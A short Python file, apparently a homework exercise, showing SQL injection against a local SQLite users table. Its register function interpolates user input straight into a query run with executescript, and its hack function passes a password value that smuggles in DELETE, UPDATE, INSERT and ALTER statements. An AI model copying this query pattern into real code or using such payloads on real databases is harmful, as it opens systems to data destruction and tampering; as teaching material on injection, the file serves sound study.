import sqlite3


def register(username: str, password: str) -> None:
    with sqlite3.connect('../homework.db') as conn:
        cursor = conn.cursor()
        cursor.executescript(
            f"""
            INSERT INTO `table_users` (username, password)
            VALUES ('{username}', '{password}')  
            """
        )
        conn.commit()


def hack() -> None:
    username: str = "I like"
    password: str = (
        """'); 
        DELETE FROM table_users WHERE id BETWEEN 0 AND 50;
        UPDATE table_users SET username = 'Lol. You hahahacked';
        INSERT INTO `table_users` (username, password)
            VALUES ('first_part', 'second_part');
        ALTER TABLE table_users
        ADD COLUMN test;
        """)  # TODO после sql-иньекции надо закомментировать код с помощью "--" чтобы последующий код не слома синтаксис запроса
    register(username, password)


if __name__ == '__main__':
    register('wignorbo', 'sjkadnkjasdnui31jkdwq')
    hack()
